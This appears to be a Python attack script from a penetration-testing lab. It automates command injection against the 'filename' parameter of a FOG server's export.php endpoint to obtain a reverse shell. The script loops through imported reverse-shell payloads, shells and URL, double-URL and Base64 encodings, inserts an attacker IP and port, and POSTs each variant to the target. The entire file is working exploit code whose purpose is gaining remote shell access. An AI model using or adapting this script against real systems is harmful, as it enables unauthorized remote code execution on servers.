from constants.rev_shell_constants import *
from constants.constants import LINE_SEPARATOR, DASH_SEPARATOR
from utils.encoder import *
from services.requester import send_post_request
from temp.req import headers, data
LINUX_REVSHELL_PAYLOADS = PAYLOADS["lin"]

IP = "192.168.45.196"
PORT = 8000

_template_url= "http://192.168.169.195/fog/management/export.php?filename=$(<CMD_INJECTION>)&type=pdf"

def iterate_binaries():
    """Iterates over all available binaries provided by the PAYLOADS dictionary
    and calls iterate_techniques function passing the binary as a parameter."""
    for binary in LINUX_REVSHELL_PAYLOADS:
        print(LINE_SEPARATOR)
        print(f"INFO: Starting attempts to obtain rev shell using {binary} payloads...")
        iterate_techniques(binary)

def iterate_techniques(binary):
    """Iterates over all available techniques for a given binary.
    Each technique is a tuple of the technique name and the actual payload.
    The payload is then passed to iterate_linux_shells function."""
    for payload_tuple in LINUX_REVSHELL_PAYLOADS[binary]:
        technique_name = payload_tuple[0]
        payload = payload_tuple[1]

        print(DASH_SEPARATOR)
        print(f"INFO: Attempting to obtain rev shell using '{technique_name}' technique...")
        print(DASH_SEPARATOR)

        iterate_linux_shells(payload)

def iterate_linux_shells(payload):
    """Iterates over all available shells for a given payload and replaces
    the placeholders for SHELL, IP and PORT. Then calls the iterate_encodings function,
    passing the processed payload and shell as parameters."""
    for linux_shell in LINUX_SHELLS:
        processed_payload = (payload.replace("<SHELL>", linux_shell)
                             .replace("<IP>", IP)
                             .replace("<PORT>", str(PORT)))

        print(f"INFO: Attempting to obtain rev shell using '{linux_shell}' as shell "
              f"with the following payload:\n{processed_payload}\n{DASH_SEPARATOR}")

        iterate_encodings(processed_payload, linux_shell)

def iterate_encodings(payload, shell):
    """Iterates over all available encodings for a given payload and creates an encoded payload.
    The function then replaces the placeholder <CMD_INJECTION> in _template_url with the encoded payload
    and calls send_request function"""
    for encoding in ENCODINGS:
        print(f"INFO: Starting attempt using '{encoding}' encoding...")
        encoded_payload = payload

        match encoding:
            case "URL":
                encoded_payload = url_encode(payload)
            case "Double URL":
                encoded_payload = double_url_encode(payload)
            case "Base64+URL":
                base64_decode_command = get_base64_decode_command(payload, shell)
                encoded_payload = url_encode(base64_decode_command)
            case "Base64+Double URL":
                base64_decode_command = get_base64_decode_command(payload, shell)
                encoded_payload = double_url_encode(base64_decode_command)

        url = _template_url.replace("<CMD_INJECTION>", encoded_payload)
        send_post_request(url, headers, data)

    print(DASH_SEPARATOR)
